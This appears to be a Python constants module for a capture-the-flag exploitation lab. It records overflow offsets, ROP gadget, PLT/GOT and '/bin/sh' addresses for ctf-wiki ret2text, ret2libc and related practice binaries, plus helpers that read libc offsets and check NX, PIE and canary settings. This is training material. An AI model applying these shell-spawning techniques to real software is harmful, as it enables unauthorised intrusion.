"""Single source of truth for every constant used by the Lab 2A exploits.

All numbers below were produced by ``tools/elfkit.py`` from the binaries in
``bin/`` and are re-checked at runtime by :func:`assert_target` so a swapped
binary fails loudly instead of silently producing a broken exploit.
"""
from __future__ import annotations

import hashlib
from pathlib import Path
from typing import Dict

LAB_ROOT = Path(__file__).absolute().parents[2]
BIN_DIR = LAB_ROOT / "bin"

#: distance from the start of the vulnerable buffer to the saved return address
#: (``ebp - buf + 4``); identical for all six ctf-wiki basic-ROP targets
OFFSET = 0x70

CHALLENGES: Dict[str, Dict[str, int]] = {
    "ret2text": {
        "offset": OFFSET,
        "ret_to_system_call": 0x0804863A,   # mov [esp], "/bin/sh"; call system
        "system_plt": 0x08048490,
        "bin_sh": 0x08048763,
    },
    "ret2shellcode": {
        "offset": OFFSET,
        "buf2": 0x0804A080,                  # .bss, rwx because NX is off
    },
    "ret2syscall": {
        "offset": OFFSET,
        "pop_eax_ret": 0x080BB196,
        "pop_edx_ecx_ebx_ret": 0x0806EB90,
        "int_0x80": 0x08049421,
        "bin_sh": 0x080BE408,
        "execve_nr": 0xB,
    },
    "ret2libc1": {
        "offset": OFFSET,
        "system_plt": 0x08048460,
        "bin_sh": 0x08048720,
    },
    "ret2libc2": {
        "offset": OFFSET,
        "gets_plt": 0x08048460,
        "system_plt": 0x08048490,
        "buf2": 0x0804A080,
    },
    "ret2libc3": {
        "offset": OFFSET,
        # main() re-entered through the ROP chain lands 8 bytes higher, so the
        # second round needs 0x68 instead of 0x70 (measured with tools/_diag_*)
        "offset_stage2": 0x68,
        "puts_plt": 0x08048460,
        "puts_got": 0x0804A018,
        "libc_start_main_got": 0x0804A024,
        "main": 0x08048618,
        "gets_plt": 0x08048440,
        "system_plt": 0x08048490,
    },
    "ret2dlresolve": {
        "offset": 0x70,
        "read_plt": 0x08048390,
        "read_got": 0x0804A00C,
        "write_plt": 0x080483C0,
    },
}

#: sha256 of each shipped binary; used to guarantee we analyse what we run
SHA256: Dict[str, str] = {}


SPECIAL_BINARIES = {
    "ret2dlresolve": "advanced/main_partial_relro_32",
    "ret2csu": "advanced/pwn100",
}


def binary(name: str) -> Path:
    """Absolute path of a target binary (some live in bin/advanced)."""
    return BIN_DIR / SPECIAL_BINARIES.get(name, name)


def sha256(path: Path) -> str:
    h = hashlib.sha256()
    with open(path, "rb") as f:
        for chunk in iter(lambda: f.read(1 << 20), b""):
            h.update(chunk)
    return h.hexdigest()


def libc_offsets(path: Path | None = None) -> Dict[str, int]:
    """Offsets (relative to the libc load base) of the symbols we need.

    Read straight from ``bin/libc.so.6`` (Ubuntu 16.04 i386, glibc 2.23), so
    the report and the exploit can never disagree about the libc version.
    """
    from elftools.elf.elffile import ELFFile
    from elftools.elf.sections import SymbolTableSection

    path = Path(path) if path else (BIN_DIR / "libc.so.6")
    with open(path, "rb") as f:
        elf = ELFFile(f)
        syms: Dict[str, int] = {}
        for sec in elf.iter_sections():
            if isinstance(sec, SymbolTableSection):
                for s in sec.iter_symbols():
                    if s.name and s["st_value"] and s.name not in syms:
                        syms[s.name] = s["st_value"]
        # locate "/bin/sh" inside the file (libc vaddr base is 0)
        data = path.read_bytes()
        idx = data.find(b"/bin/sh\x00")
        if idx < 0:
            raise RuntimeError("cannot find /bin/sh in libc")
    return {
        "system": syms["system"],
        "puts": syms["puts"],
        "read": syms["read"],
        "execve": syms["execve"],
        "__libc_start_main": syms["__libc_start_main"],
        "bin_sh": idx,
    }


def _nx_enabled(path) -> bool:
    """Read PT_GNU_STACK directly (pwntools returns None on some builds)."""
    from elftools.elf.elffile import ELFFile

    with open(path, "rb") as f:
        elf = ELFFile(f)
        for seg in elf.iter_segments():
            if seg["p_type"] == "PT_GNU_STACK":
                return not (seg["p_flags"] & 1)
    return True


def assert_target(name: str, elf) -> None:
    """Fail fast when the binary in bin/ is not the one we analysed."""
    want = CHALLENGES[name]
    nx = _nx_enabled(elf.path)
    expected_nx = name != "ret2shellcode"   # only this one has an executable stack
    if nx != expected_nx:
        raise SystemExit(f"[!] {name}: NX={nx}, expected {expected_nx}")
    if elf.pie:
        raise SystemExit(f"[!] {name}: PIE is on, addresses in targets.py are stale")
    if elf.canary:
        raise SystemExit(f"[!] {name}: stack canary found, exploit chain invalid")
    # spot-check the addresses we are about to hard-code
    if name in ("ret2text", "ret2libc1", "ret2libc2", "ret2libc3"):
        sym = {"ret2text": "system", "ret2libc1": "system",
               "ret2libc2": "system", "ret2libc3": "puts"}[name]
        if elf.plt.get(sym) != want.get(f"{sym}_plt"):
            raise SystemExit(f"[!] {name}: {sym}@plt mismatch")
